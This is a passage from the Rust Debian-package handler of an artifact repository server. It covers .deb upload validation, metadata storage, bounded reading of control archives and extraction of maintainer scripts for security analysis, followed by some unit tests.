                DebPackageRoute::Flat { raw_path, .. } => {
                    gate_flat_request(&filter, base, raw_path).is_ok()
                }
            }
        }
    };
    let scanned = |(id, key, upstream): crate::api::handlers::proxy_scan_archive::ScannedRemote,
                   policy: proxy_helpers::MemberScanPolicy,
                   disposition: Option<String>| async move {
        let (expected_sha256, release) =
            deb_member_digest_and_release(state, proxy, (id, &key, &upstream), route).await?;
        serve_scanned_deb(
            state,
            proxy,
            (id, &key, &upstream),
            cache_key,
            policy,
            ctx,
            DebPackage {
                release,
                expected_sha256,
            },
            disposition.as_deref(),
        )
        .await
    };
    crate::api::handlers::proxy_scan_archive::serve_scanned_package_download_over(
        state,
        auth,
        repo,
        scanned_route,
        false,
        ctx,
        keep,
        scanned,
    )
    .await
}

pub(crate) struct DebianPackageUpload {
    artifact_path: String,
    component: String,
    deb_info: DebInfo,
    control: DebControl,
    metadata: serde_json::Value,
}

#[allow(clippy::result_large_err)]
fn prepare_debian_upload(
    component: &str,
    path: &str,
    body: &[u8],
) -> Result<DebianPackageUpload, Response> {
    parse_debian_upload(component, path, body)
        .map_err(|message| (StatusCode::BAD_REQUEST, message).into_response())
}

/// Parse and validate a `.deb` destined for `pool/<component>/<path>`: the
/// file name must be `{name}_{version}_{arch}.deb`, the control file must be
/// readable, and its Package/Version/Architecture must match the file name.
/// Every failure is a client error, returned as its message. `body` only
/// needs to reach the end of the `control.tar` member.
fn parse_debian_upload(
    component: &str,
    path: &str,
    body: &[u8],
) -> Result<DebianPackageUpload, String> {
    let filename = path.rsplit('/').next().unwrap_or(path);
    let deb_info = parse_deb_filename(filename).ok_or_else(|| {
        "Invalid Debian package filename. Expected {name}_{version}_{arch}.deb".to_string()
    })?;
    let control = DebianHandler::extract_control(body)
        .map_err(|e| format!("Invalid Debian package metadata: {}", e))?;
    validate_debian_control_matches_filename(&deb_info, &control)?;

    let artifact_path = format!("pool/{}/{}", component, path);
    let metadata = build_debian_artifact_metadata(
        component,
        &artifact_path,
        filename,
        &deb_info.package_type,
        &control,
    );

    Ok(DebianPackageUpload {
        artifact_path,
        component: component.to_string(),
        deb_info,
        control,
        metadata,
    })
}

fn validate_debian_control_matches_filename(
    deb_info: &DebInfo,
    control: &DebControl,
) -> Result<(), String> {
    let mismatch = |field: &str, from_name: &str, from_control: &str| {
        format!("{field} mismatch: filename says '{from_name}' but control says '{from_control}'")
    };
    if control.package != deb_info.name {
        return Err(mismatch("Package name", &deb_info.name, &control.package));
    }
    if control.version != deb_info.version {
        return Err(mismatch("Version", &deb_info.version, &control.version));
    }
    if control.architecture != deb_info.arch {
        return Err(mismatch(
            "Architecture",
            &deb_info.arch,
            &control.architecture,
        ));
    }
    Ok(())
}

fn build_debian_artifact_metadata(
    component: &str,
    artifact_path: &str,
    filename: &str,
    package_type: &str,
    control: &DebControl,
) -> serde_json::Value {
    serde_json::json!({
        "format": "debian",
        "package": &control.package,
        "name": &control.package,
        "version": &control.version,
        "architecture": &control.architecture,
        "component": component,
        "filename": filename,
        "path": artifact_path,
        "package_type": package_type,
        "description": &control.description,
        "maintainer": &control.maintainer,
        "installed_size": control.installed_size,
        "depends": &control.depends,
        "pre_depends": &control.pre_depends,
        "recommends": &control.recommends,
        "suggests": &control.suggests,
        "conflicts": &control.conflicts,
        "provides": &control.provides,
        "replaces": &control.replaces,
        "section": &control.section,
        "priority": &control.priority,
        "homepage": &control.homepage,
        "source": &control.source,
        "control": control,
    })
}

fn build_debian_package_catalog_metadata(upload: &DebianPackageUpload) -> serde_json::Value {
    serde_json::json!({
        "format": "debian",
        "architecture": &upload.control.architecture,
        "component": &upload.component,
        "package_type": &upload.deb_info.package_type,
        "section": &upload.control.section,
        "priority": &upload.control.priority,
        "maintainer": &upload.control.maintainer,
        "homepage": &upload.control.homepage,
        "source": &upload.control.source,
    })
}

fn package_description(control: &DebControl) -> Option<&str> {
    control
        .description
        .as_deref()
        .filter(|description| !description.trim().is_empty())
}

fn should_enqueue_debian_sync_tasks(headers: &HeaderMap) -> bool {
    !super::is_replication_request(headers)
}

async fn persist_debian_upload(
    state: &SharedState,
    repo: &RepoInfo,
    upload: &DebianPackageUpload,
    body: Bytes,
    user_id: Option<uuid::Uuid>,
    enqueue_sync_tasks: bool,
) -> Result<crate::models::artifact::Artifact, Response> {
    let existing = sqlx::query_scalar!(
        "SELECT id FROM artifacts WHERE repository_id = $1 AND path = $2 AND is_deleted = false",
        repo.id,
        upload.artifact_path
    )
    .fetch_optional(&state.db)
    .await
    .map_err(crate::api::handlers::db_err)?;

    if existing.is_some() {
        return Err((StatusCode::CONFLICT, "Package already exists").into_response());
    }

    // GHSA-2f3m-rx6c-qp6f: a trashed package comes back with its own bytes
    // only. An unchecked purge dropped the tombstone before the service's
    // release-immutability check could read it.
    super::purge_tombstone_for_republish(
        &state.db,
        crate::models::repository::RepositoryFormat::Debian,
        repo.id,
        &upload.artifact_path,
        &ArtifactService::calculate_sha256(&body),
    )
    .await?;

    let storage = state
        .storage_for_repo(&repo.storage_location())
        .map_err(|e| e.into_response())?;
    let artifact_service = state.create_artifact_service(storage);
    // `Bytes` is refcounted: this keeps the upload body readable for the
    // maintainer-script pass below without copying it.
    let analysis_body = body.clone();
    // #6317: the control document `Packages` renders from commits in the same
    // transaction as the artifact row. Written as a separate step after the
    // commit, a pool timeout there answered 503 for a stored package (whose
    // retry then got 409) and left it out of the index.
    let artifact = artifact_service
        .upload_with_commit_metadata(
            repo.id,
            &upload.artifact_path,
            &upload.control.package,
            Some(&upload.control.version),
            DEBIAN_BINARY_CONTENT_TYPE,
            body,
            user_id,
            // #4889: queue below, once the upload has committed.
            false,
            // #6346: `record_debian_package_extras` registers the catalog row
            // once, with the control file's description.
            crate::services::artifact_service::CatalogRegistration::Caller,
            Some(crate::services::artifact_service::CommitMetadata {
                format: "debian",
                metadata: upload.metadata.clone(),
            }),
        )
        .await
        .map_err(|e| e.into_response())?;

    record_debian_package_extras(
        &state.db,
        repo.id,
        artifact.id,
        artifact.size_bytes,
        &artifact.checksum_sha256,
        upload,
        &analysis_body,
    )
    .await;

    if enqueue_sync_tasks {
        super::queue_push_sync_tasks_now(
            &state.db,
            repo.id,
            artifact.id,
            &upload.artifact_path,
            artifact.size_bytes,
        )
        .await;
    }

    Ok(artifact)
}

/// What a Debian upload records once its `artifacts` row and the `debian`
/// control document (which `Packages` renders from) exist: maintainer-script
/// analysis (#4033), the package catalog row and the repository `updated_at`
/// bump, all best-effort. The native upload commits the control document with
/// the row (#6317), as the generic chunked completion (#1846) and the
/// migration importer (#4657) do, and calls this once it commits, so a `.deb`
/// gets the same records whichever way it arrived.
pub(crate) async fn record_debian_package_extras(
    db: &PgPool,
    repo_id: uuid::Uuid,
    artifact_id: uuid::Uuid,
    size_bytes: i64,
    checksum_sha256: &str,
    upload: &DebianPackageUpload,
    deb_head: &[u8],
) {
    // `preinst`/`postinst`/`prerm`/`postrm` run as root on `apt install`
    // (#4033). Best-effort: the artifact row is already committed.
    let (scripts, unanalyzed, completeness) =
        extract_deb_maintainer_scripts_waiting(deb_head).await;
    debug_assert!(
        scripts
            .iter()
            .chain(unanalyzed.iter().map(|u| &u.script))
            .all(|s| s.kind.runs_as_root()),
        "debian maintainer scripts are root-privileged hooks"
    );
    if let Err(e) =
        record_install_scripts(db, artifact_id, "debian", scripts, unanalyzed, completeness).await
    {
        tracing::warn!(
            artifact_id = %artifact_id,
            error = %e,
            "debian maintainer-script analysis could not be recorded"
        );
    }

    PackageService::new(db.clone())
        .try_create_or_update_from_artifact(
            repo_id,
            &upload.control.package,
            &upload.control.version,
            size_bytes,
            checksum_sha256,
            package_description(&upload.control),
            Some(build_debian_package_catalog_metadata(upload)),
        )
        .await;

    let _ = sqlx::query!(
        "UPDATE repositories SET updated_at = NOW() WHERE id = $1",
        repo_id,
    )
    .execute(db)
    .await;
}

// ---------------------------------------------------------------------------
// Generic chunked completion of a `.deb` (#1846)
// ---------------------------------------------------------------------------

/// Largest `control.tar` member a chunked `.deb` completion reads into memory.
/// Real control archives are kilobytes (maintainer scripts, `md5sums`); the
/// native upload routes hold the whole package in memory, so this is a looser
/// bound than theirs, not a tighter one.
const STAGED_DEB_CONTROL_MAX: u64 = 64 * 1024 * 1024;

/// ar members walked looking for `control.tar*` before giving up. dpkg
/// requires it as the second member; a few extra allow for tooling that
/// inserts signature members.
const STAGED_DEB_MAX_MEMBERS: usize = 16;

/// A `.deb` that arrived through the generic chunked upload flow
/// (`/api/v1/uploads`), parsed and validated exactly as the native upload
/// routes do, ready for [`record_debian_package_extras`] once its `artifacts`
/// row exists.
pub(crate) struct StagedDebianPackage {
    upload: DebianPackageUpload,
    /// The package's head through the end of its `control.tar` member: all the
    /// control parse and the maintainer-script analysis read.
    deb_head: Vec<u8>,
}

impl StagedDebianPackage {
    /// The parsed upload and the package head, as [`record_debian_package_extras`]
    /// takes them once the artifact row exists.
    pub(crate) fn parts(&self) -> (&DebianPackageUpload, &[u8]) {
        (&self.upload, &self.deb_head)
    }

    /// The `artifact_metadata` control document (`format = 'debian'`) the
    /// native upload stores, which `Packages` and `Release` render from.
    pub(crate) fn control_document(&self) -> &serde_json::Value {
        &self.upload.metadata
    }
}

/// Split a Debian repository artifact path into `(component, path)` when it is
/// a binary package in the pool, the layout `Packages` indexes
/// (`pool/<component>/.../<file>.deb`, also `.udeb`/`.ddeb`). Anything else
/// (a source tarball, a file outside `pool/`) is not finalized as a package.
pub(crate) fn staged_package_target(artifact_path: &str) -> Option<(&str, &str)> {
    let (component, path) = artifact_path.strip_prefix("pool/")?.split_once('/')?;
    let filename = path.rsplit('/').next()?;
    let is_package = [".deb", ".udeb", ".ddeb"]
        .iter()
        .any(|ext| filename.ends_with(ext));
    (!component.is_empty() && is_package).then_some((component, path))
}

/// The `(package, version)` a pool `.deb` path names, read from its
/// `{name}_{version}_{arch}.deb` file name. Known before the bytes are, so
/// the chunked completion's immutability gate checks the same coordinates the
/// row is written with ([`parse_debian_upload`] later requires the control
/// file to agree).
pub(crate) fn package_coordinates_from_path(artifact_path: &str) -> Option<(String, String)> {
    let (_, path) = staged_package_target(artifact_path)?;
    let info = parse_deb_filename(path.rsplit('/').next()?)?;
    Some((info.name, info.version))
}

/// Read a staged `.deb`'s head through the end of its `control.tar` member,
/// seeking past the members before it, so a multi-GiB package costs one
/// bounded read instead of a full buffer. The result is a valid ar prefix
/// (`!<arch>` + the control member) for [`DebianHandler::control_tar_member`].
async fn read_deb_head(file: &std::path::Path) -> io::Result<Vec<u8>> {
    use tokio::io::{AsyncReadExt, AsyncSeekExt};
    let invalid = |msg: &str| io::Error::new(io::ErrorKind::InvalidData, msg.to_string());

    let mut f = tokio::fs::File::open(file).await?;
    let mut head = vec![0u8; 8];
    f.read_exact(&mut head)
        .await
        .map_err(|_| invalid("not an ar archive"))?;
    if head != b"!<arch>\n" {
        return Err(invalid("not an ar archive"));
    }
    for _ in 0..STAGED_DEB_MAX_MEMBERS {
        let mut header = [0u8; 60];
        if f.read_exact(&mut header).await.is_err() {
            break;
        }
        let name = std::str::from_utf8(&header[..16])
            .unwrap_or("")
            .trim()
            .trim_end_matches('/');
        let size: u64 = std::str::from_utf8(&header[48..58])
            .unwrap_or("0")
            .trim()
            .parse()
            .unwrap_or(0);
        if name.starts_with("control.tar") {
            if size > STAGED_DEB_CONTROL_MAX {
                return Err(invalid("control.tar member is too large"));
            }
            head.extend_from_slice(&header);
            (&mut f).take(size).read_to_end(&mut head).await?;
            return Ok(head);
        }
        f.seek(io::SeekFrom::Current((size + size % 2) as i64))
            .await?;
    }
    Err(invalid("control.tar not found in .deb file"))
}

/// Read a stored `.deb`'s head through the end of its `control.tar` member
/// with ranged storage reads, so the source-free backfill (#4740) validates a
/// package without downloading the whole file. The result is the same ar
/// prefix [`read_deb_head`] produces.
async fn read_deb_head_from_storage(
    storage: &dyn StorageBackend,
    storage_key: &str,
) -> Result<Vec<u8>, String> {
    let invalid = |msg: &str| format!("Invalid Debian package metadata: {msg}");
    let read = |offset: u64, length: usize| storage.get_range(storage_key, offset, length);
    // The reason lands in the admin backfill response and its audit row, so it
    // names the failure's class in fixed words and logs the raw error, which
    // quotes the object store and carries the storage-class marker (#5685).
    let unreadable = |e: crate::error::AppError| {
        format!(
            "could not read stored .deb: {}",
            crate::api::handlers::storage_err_message(&e)
        )
    };

    let magic = read(0, 8).await.map_err(unreadable)?;
    if magic.as_ref() != b"!<arch>\n" {
        return Err(invalid("not an ar archive"));
    }
    let mut head = magic.to_vec();
    let mut offset = 8u64;
    for _ in 0..STAGED_DEB_MAX_MEMBERS {
        let header = match read(offset, 60).await {
            Ok(header) if header.len() == 60 => header,
            Ok(_) => break,
            Err(e) => return Err(unreadable(e)),
        };
        let name = std::str::from_utf8(&header[..16])
            .unwrap_or("")
            .trim()
            .trim_end_matches('/');
        let size: u64 = std::str::from_utf8(&header[48..58])
            .unwrap_or("0")
            .trim()
            .parse()
            .unwrap_or(0);
        if name.starts_with("control.tar") {
            if size > STAGED_DEB_CONTROL_MAX {
                return Err(invalid("control.tar member is too large"));
            }
            let body_offset = offset
                .checked_add(60)
                .ok_or_else(|| invalid("ar member offset overflow"))?;
            let body_len =
                usize::try_from(size).map_err(|_| invalid("control.tar member is too large"))?;
            let body = read(body_offset, body_len).await.map_err(unreadable)?;
            if body.len() != body_len {
                return Err(invalid("truncated ar member"));
            }
            head.extend_from_slice(&header);
            head.extend_from_slice(&body);
            return Ok(head);
        }
        let member_len = 60u64
            .checked_add(size)
            .and_then(|len| len.checked_add(size % 2))
            .ok_or_else(|| invalid("ar member offset overflow"))?;
        offset = offset
            .checked_add(member_len)
            .ok_or_else(|| invalid("ar member offset overflow"))?;
    }
    Err(invalid("control.tar not found in stored .deb"))
}

/// Parse and validate a `.deb` head for `artifact_path`. Shared by the chunked
/// completion's staged file, the migration importer, and the source-free
/// backfill's stored object.
async fn finalize_from_head(
    artifact_path: &str,
    deb_head: Vec<u8>,
) -> Result<Option<StagedDebianPackage>, String> {
    let Some((component, path)) = staged_package_target(artifact_path) else {
        return Ok(None);
    };
    let (component, path) = (component.to_string(), path.to_string());
    tokio::task::spawn_blocking(move || {
        parse_debian_upload(&component, &path, &deb_head)
            .map(|upload| Some(StagedDebianPackage { upload, deb_head }))
    })
    .await
    .map_err(|e| format!("Debian package parse failed: {e}"))?
}

/// Format-native finalize for a `.deb` completed through the generic chunked
/// flow (#1846): parse and validate the control file of the staged package at
/// `file` exactly as `PUT /debian/{repo}/pool/...` does. `Ok(None)` when
/// `artifact_path` is not a pool package (nothing format-specific to record);
/// `Err` carries the client-facing reason a package the native routes would
/// refuse with 400 is refused.
pub(crate) async fn finalize_from_staged(
    artifact_path: &str,
    file: &std::path::Path,
) -> Result<Option<StagedDebianPackage>, String> {
    if staged_package_target(artifact_path).is_none() {
        return Ok(None);
    }
    let deb_head = read_deb_head(file)
        .await
        .map_err(|e| format!("Invalid Debian package metadata: {e}"))?;
    finalize_from_head(artifact_path, deb_head).await
}

/// Validate a `.deb` already stored under `storage_key` without reading its
/// payload bytes (#4740). Returns `Ok(None)` when `artifact_path` is not a
/// canonical `pool/<component>/.../<file>.deb` package path.
pub(crate) async fn finalize_from_storage(
    artifact_path: &str,
    storage: &dyn StorageBackend,
    storage_key: &str,
) -> Result<Option<StagedDebianPackage>, String> {
    if staged_package_target(artifact_path).is_none() {
        return Ok(None);
    }
    let deb_head = read_deb_head_from_storage(storage, storage_key).await?;
    finalize_from_head(artifact_path, deb_head).await
}

// ---------------------------------------------------------------------------
// PUT /debian/{repo_key}/pool/{component}/*path — Upload .deb
// ---------------------------------------------------------------------------

async fn pool_upload(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path((repo_key, component, path)): Path<(String, String, String)>,
    headers: HeaderMap,
    UploadBody(body): UploadBody,
) -> Result<Response, Response> {
    // GHSA-vvc3-h39c-mrq5: enforce token scope before processing.
    let user_id = require_auth_basic_scope(auth, "debian", "write:artifacts")?.user_id;
    let repo = resolve_debian_repo(&state.db, &repo_key).await?;
    proxy_helpers::reject_write_if_not_hosted(&repo.repo_type)?;
    repo.reject_if_promotion_only(false)?;

    let upload = prepare_debian_upload(&component, &path, &body)?;
    persist_debian_upload(
        &state,
        &repo,
        &upload,
        body,
        Some(user_id),
        should_enqueue_debian_sync_tasks(&headers),
    )
    .await?;

    info!(
        "Debian upload: {} {} {} to repo {} (component: {})",
        upload.control.package,
        upload.control.version,
        upload.control.architecture,
        repo_key,
        component
    );

    Ok(Response::builder()
        .status(StatusCode::CREATED)
        .body(Body::from("Created"))
        .unwrap())
}

// ---------------------------------------------------------------------------
// POST /debian/{repo_key}/upload — Upload .deb (raw body, filename in header)
// ---------------------------------------------------------------------------

async fn upload_raw(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path(repo_key): Path<String>,
    headers: HeaderMap,
    UploadBody(body): UploadBody,
) -> Result<Response, Response> {
    // GHSA-vvc3-h39c-mrq5: enforce token scope before processing.
    let user_id = require_auth_basic_scope(auth, "debian", "write:artifacts")?.user_id;
    let repo = resolve_debian_repo(&state.db, &repo_key).await?;
    proxy_helpers::reject_write_if_not_hosted(&repo.repo_type)?;
    repo.reject_if_promotion_only(false)?;

    // Extract filename from X-Filename or Content-Disposition header
    let filename = headers
        .get("X-Filename")
        .and_then(|v| v.to_str().ok())
        .or_else(|| {
            headers
                .get("Content-Disposition")
                .and_then(|v| v.to_str().ok())
                .and_then(|v| {
                    v.split("filename=")
                        .nth(1)
                        .map(|s| s.trim_matches('"').trim_matches('\''))
                })
        })
        .ok_or_else(|| {
            (
                StatusCode::BAD_REQUEST,
                "Missing filename. Provide X-Filename header or Content-Disposition with filename",
            )
                .into_response()
        })?
        .to_string();

    let deb_info = parse_deb_filename(&filename).ok_or_else(|| {
        (
            StatusCode::BAD_REQUEST,
            "Invalid Debian package filename. Expected {name}_{version}_{arch}.deb",
        )
            .into_response()
    })?;

    let component = "main";
    let artifact_path = DebianHandler::get_pool_path(component, &deb_info.name, &filename);
    let path = artifact_path
        .strip_prefix("pool/main/")
        .unwrap_or(&artifact_path)
        .to_string();
    let upload = prepare_debian_upload(component, &path, &body)?;
    let artifact = persist_debian_upload(
        &state,
        &repo,
        &upload,
        body,
        Some(user_id),
        should_enqueue_debian_sync_tasks(&headers),
    )
    .await?;

    info!(
        "Debian upload (raw): {} {} {} to repo {}",
        upload.control.package, upload.control.version, upload.control.architecture, repo_key
    );

    Ok(Response::builder()
        .status(StatusCode::CREATED)
        .header(CONTENT_TYPE, "application/json")
        .body(Body::from(
            serde_json::json!({
                "status": "created",
                "package": &upload.control.package,
                "version": &upload.control.version,
                "architecture": &upload.control.architecture,
                "path": &upload.artifact_path,
                "sha256": &artifact.checksum_sha256,
                "size": artifact.size_bytes,
            })
            .to_string(),
        ))
        .unwrap())
}

// ---------------------------------------------------------------------------
// Maintainer-script analysis (#4033)
// ---------------------------------------------------------------------------

/// Map a `control.tar` member name to the maintainer-script hook it is.
///
/// dpkg recognises exactly these four names; `config`, `templates`,
/// `triggers`, `md5sums` and the like are data, not code that dpkg runs.
fn deb_maintainer_script_kind(name: &str) -> Option<ScriptKind> {
    match name {
        "preinst" => Some(ScriptKind::DebPreInst),
        "postinst" => Some(ScriptKind::DebPostInst),
        "prerm" => Some(ScriptKind::DebPreRm),
        "postrm" => Some(ScriptKind::DebPostRm),
        _ => None,
    }
}

/// Pick the decompressor for a `control.tar*` member from its extension, the
/// same dispatch [`DebianHandler::extract_control`] uses.
fn control_tar_decoder<'a>(
    member_name: &str,
    data: &'a [u8],
) -> std::result::Result<Box<dyn Read + 'a>, String> {
    Ok(if member_name.ends_with(".gz") {
        Box::new(GzDecoder::new(data))
    } else if member_name.ends_with(".xz") {
        Box::new(XzDecoder::new(data))
    } else if member_name.ends_with(".bz2") {
        Box::new(bzip2::read::BzDecoder::new(data))
    } else if member_name.ends_with(".zst") || member_name.ends_with(".zstd") {
        Box::new(
            zstd::stream::read::Decoder::new(data)
                .map_err(|e| format!("invalid zstd stream: {e}"))?,
        )
    } else {
        Box::new(data)
    })
}

/// The interpreter named by a script's `#!` line, if it has one.
///
/// dpkg runs a maintainer script by executing it, so the shebang is what
/// decides the language: `#!/usr/bin/perl` is legal and common. Returns the
/// remainder of the line (`/usr/bin/env python3`, `/bin/sh -e`) for
/// [`super::rpm::is_shell_interpreter`] to classify.
fn shebang_interpreter(body: &str) -> Option<&str> {
    body.lines().next()?.strip_prefix("#!").map(str::trim)
}

/// Walk a decoded `control.tar` once and capture every maintainer script.
///
/// Bounded exactly like `bounded_archive`'s single-entry readers (#2556): the
/// decoded stream carries the total-byte budget, the walk stops at the shared
/// entry-count cap, and each member is read through the per-entry cap. Every
/// way the walk can fall short is reported in the returned [`Completeness`]:
/// a stream that yields no entry at all is `NotRead`; a walk that stopped
/// early, a script over its cap, or a script that is not valid UTF-8 (still
/// analysed after lossy decoding, since the hostile part of a script is
/// rarely the part that is not UTF-8) is `Partial` with the reason spelled
/// out.
///
/// A script under a non-shell interpreter (`#!/usr/bin/perl`) is returned in
/// the second list, un-analysed, with a sentence saying why: it exists and
/// runs as root, so its body is stored, but shell rules over Perl would be
/// wrong in both directions. That alone does not make the package `Partial`
/// — every byte was read, and declining to judge one script is a fact
/// carried by that script's own row.
type ExtractedScripts = (Vec<InstallScript>, Vec<UnanalyzedScript>, Completeness);

fn collect_deb_maintainer_scripts<R: Read>(decoded: R) -> ExtractedScripts {
    use crate::util::bounded_archive::{
        budgeted, max_ingest_archive_entries, read_capped, MAX_INGEST_METADATA_ENTRY_BYTES,
    };

    let mut archive = tar::Archive::new(budgeted(decoded));
    let entries = match archive.entries() {
        Ok(entries) => entries,
        Err(e) => {
            return (
                Vec::new(),
                Vec::new(),
                Completeness::NotRead {
                    reason: format!("control.tar could not be opened: {e}"),
                },
            )
        }
    };

    let mut scripts = Vec::new();
    let mut unanalyzed = Vec::new();
    let mut problems: Vec<String> = Vec::new();
    let mut scripts_seen: i32 = 0;
    let max_entries = max_ingest_archive_entries();
    let mut entries_seen: u64 = 0;
    for entry in entries {
        let mut entry = match entry {
            Ok(entry) => entry,
            Err(e) => {
                if entries_seen == 0 {
                    return (
                        Vec::new(),
                        Vec::new(),
                        Completeness::NotRead {
                            reason: format!("control.tar could not be read: {e}"),
                        },
                    );
                }
                problems.push(format!("control.tar walk stopped early: {e}"));
                break;
            }
        };
        entries_seen += 1;
        if entries_seen > max_entries {
            problems.push("control.tar exceeds the entry-count cap".to_string());
            break;
        }
        let path = match entry.path() {
            Ok(path) => path.to_string_lossy().into_owned(),
            Err(_) => continue,
        };
        let name = path.trim_start_matches("./");
        let Some(kind) = deb_maintainer_script_kind(name) else {
            continue;
        };
        scripts_seen += 1;
        match read_capped(&mut entry, MAX_INGEST_METADATA_ENTRY_BYTES, name) {
            Ok(bytes) => {
                let body = String::from_utf8_lossy(&bytes);
                if matches!(body, std::borrow::Cow::Owned(_)) {
                    problems.push(format!(
                        "{name} is not valid UTF-8; analysed after lossy decoding"
                    ));
                }
                let script = make_inline_script(kind, &format!("control.tar#{name}"), &body);
                match shebang_interpreter(&body) {
                    Some(interp) if !super::rpm::is_shell_interpreter(interp) => {
                        unanalyzed.push(UnanalyzedScript {
                            original_size_bytes: bytes.len() as i64,
                            script,
                            reason: format!(
                                "{name} runs under {interp}, which the shell rules do not cover"
                            ),
                        });
                    }
                    _ => scripts.push(script),
                }
            }
            Err(e) => problems.push(format!("{name} was not read: {e}")),
        }
    }

    let completeness = if problems.is_empty() {
        Completeness::Complete
    } else {
        Completeness::Partial {
            reason: problems.join("; "),
            files_read: (scripts.len() + unanalyzed.len()) as i32,
            files_total: scripts_seen,
        }
    };
    (scripts, unanalyzed, completeness)
}

/// Extract the maintainer scripts from an uploaded `.deb`.
///
/// Never fails: a package that cannot be opened yields no scripts and a
/// `NotRead` completeness naming the reason, so the analysis row says "could
/// not look" rather than "nothing found". The caller holds the shared
/// ingest-extraction permit across this decode (see
/// [`extract_deb_maintainer_scripts_waiting`]).
fn extract_deb_maintainer_scripts(body: &[u8]) -> ExtractedScripts {
    let not_read = |reason: String| (Vec::new(), Vec::new(), Completeness::NotRead { reason });
    let (member_name, data) = match DebianHandler::control_tar_member(body) {
        Ok(found) => found,
        Err(e) => return not_read(format!("control.tar could not be located: {e}")),
    };
    match control_tar_decoder(member_name, data).map(collect_deb_maintainer_scripts) {
        Ok(result) => result,
        Err(e) => not_read(format!("{member_name} could not be decoded: {e}")),
    }
}

/// [`extract_deb_maintainer_scripts`] under the shared ingest-extraction
/// permit. On saturation it waits briefly for a slot (#6230): a fast-fail
/// acquire always lost to queued uploads, so a burst recorded every package
/// as unread. A server still saturated after the wait is `NotRead`, not a
/// clean result.
async fn extract_deb_maintainer_scripts_waiting(body: &[u8]) -> ExtractedScripts {
    crate::util::bounded_archive::with_ingest_extraction_waiting(|| {
        extract_deb_maintainer_scripts(body)
    })
    .await
    .unwrap_or_else(|e| {
        (
            Vec::new(),
            Vec::new(),
            Completeness::NotRead {
                reason: format!("extraction slot unavailable: {e}"),
            },
        )
    })
}

#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod tests {
    use super::*;

    /// #3454 revert-proof: `maybe_invalidate_by_epoch` derives its metadata key
    /// from the LIVE `proxy.cache_scope()`. Seeds a stale scoped cache entry and
    /// a newer release epoch, then asserts the SCOPED entry is invalidated. A
    /// revert of the debian hunk to `unscoped()` derives the unscoped metadata
    /// key, finds no sidecar there, returns early, and the scoped entry
    /// survives — so this test fails.
    #[tokio::test]
    async fn maybe_invalidate_by_epoch_uses_scoped_key_3454() {
        use crate::api::handlers::test_db_helpers as tdh;
        use crate::services::proxy_service::CacheKeys;
        use crate::services::storage_service::StorageBackend;
        let pool = tdh::lazy_pool();
        let scope = crate::services::proxy_cache_scope::ProxyCacheScope::from_env_and_identity(
            Some("prod-eu"),
            uuid::Uuid::from_u128(0x3454_0000_0000_0000_0000_0000_0000_0001),
        )
        .unwrap();
        let (proxy, backend) = tdh::build_scoped_presign_proxy(pool.clone(), scope.clone());

        let repo_key = "apt-remote";
        let distribution = "bookworm";
        // A mutable dists index (Packages), so the immutable short-circuit does
        // not skip invalidation.
        let path = "dists/bookworm/main/binary-amd64/Packages";

        // Seed a STALE cache entry (cached_at well in the past) at the SCOPED
        // keys the proxy will derive.
        let keys = CacheKeys::derive(&scope, repo_key, path).unwrap();
        assert!(keys.content.contains("proxy-cache/prod-eu/apt-remote/"));
        let stale = crate::services::proxy_service::CacheMetadata {
            cached_at: chrono::Utc::now() - chrono::Duration::hours(2),
            upstream_etag: None,
            storage_etag: None,
            last_modified: None,
            negative_cached_until: None,
            quarantine_until: None,
            expires_at: chrono::Utc::now() + chrono::Duration::hours(1),
            content_type: Some("text/plain".to_string()),
            content_encoding: None,
            upstream_commit_sha: None,
            size_bytes: 3,
            checksum_sha256: String::new(),
        };
        backend
            .put(&keys.content, bytes::Bytes::from_static(b"idx"))
            .await
            .unwrap();
        backend
            .put(
                &keys.metadata,
                bytes::Bytes::from(serde_json::to_vec(&stale).unwrap()),
            )
            .await
            .unwrap();

        // The Release changed AFTER our entry was cached -> epoch is newer.
        proxy
            .write_release_epoch(repo_key, distribution, chrono::Utc::now())
            .await;

        assert!(
            backend.exists(&keys.content).await.unwrap(),
            "fixture: the stale entry must exist before invalidation"
        );

        maybe_invalidate_by_epoch(proxy.as_ref(), repo_key, distribution, path).await;

        assert!(
            !backend.exists(&keys.content).await.unwrap(),
            "epoch invalidation missed the scoped cache entry (a revert to unscoped \
             derives a different key and leaves it stale)"
        );
        assert!(
            !backend.exists(&keys.metadata).await.unwrap(),
            "the scoped sidecar must be evicted with its body"
        );
    }

    fn package_entry(
        name: &str,
        version: &str,
        arch: &str,
        filename: &str,
        size: i64,
        sha256: &str,
        description: &str,
    ) -> PackageEntry {
        PackageEntry {
            control: DebControl {
                package: name.to_string(),
                version: version.to_string(),
                architecture: arch.to_string(),
                description: Some(description.to_string()),
                ..DebControl::default()
            },
            filename: filename.to_string(),
            size,
            sha256: sha256.to_string(),
            sha1: None,
            md5: None,
        }
    }

    // -----------------------------------------------------------------------
    // #2460 P2 — pre-fetch filter gate
    // -----------------------------------------------------------------------

    #[test]
    fn test_catchall_component_scoping() {
        // Component-scoped metadata paths return their component.
        assert_eq!(catchall_component("main/i18n/Translation-en"), Some("main"));
        assert_eq!(
            catchall_component("contrib/dep11/Components-amd64.yml.gz"),
            Some("contrib")
        );
        assert_eq!(catchall_component("main/Contents-amd64.gz"), Some("main"));
        // Dist-level (non component-scoped) paths return None.
        assert_eq!(catchall_component("Contents-amd64.gz"), None);
        assert_eq!(catchall_component("Release"), None);
        assert_eq!(catchall_component("by-hash/SHA256/abcdef"), None);
    }

    #[test]
    fn test_filter_decision_empty_allows_everything() {
        let filter = DebianRepositoryConfig::default();
        assert!(
            debian_filter_decision(&filter, Some("bookworm"), Some("contrib"), Some("arm64"))
                .is_ok()
        );
    }

    #[test]
    fn test_filter_decision_allows_in_allowlist() {
        let filter = DebianRepositoryConfig {
            distribution_paths: vec!["bookworm".to_string()],
            components: vec!["main".to_string()],
            architectures: vec!["amd64".to_string()],
            ..Default::default()
        };
        assert!(
            debian_filter_decision(&filter, Some("bookworm"), Some("main"), Some("amd64")).is_ok()
        );
        // Arch-independent packages are always permitted.
        assert!(
            debian_filter_decision(&filter, Some("bookworm"), Some("main"), Some("all")).is_ok()
        );
    }

    #[test]
    fn test_filter_decision_denies_out_of_allowlist_with_404() {
        let filter = DebianRepositoryConfig {
            distribution_paths: vec!["bookworm".to_string()],
            components: vec!["main".to_string()],
            architectures: vec!["amd64".to_string()],
            ..Default::default()
        };
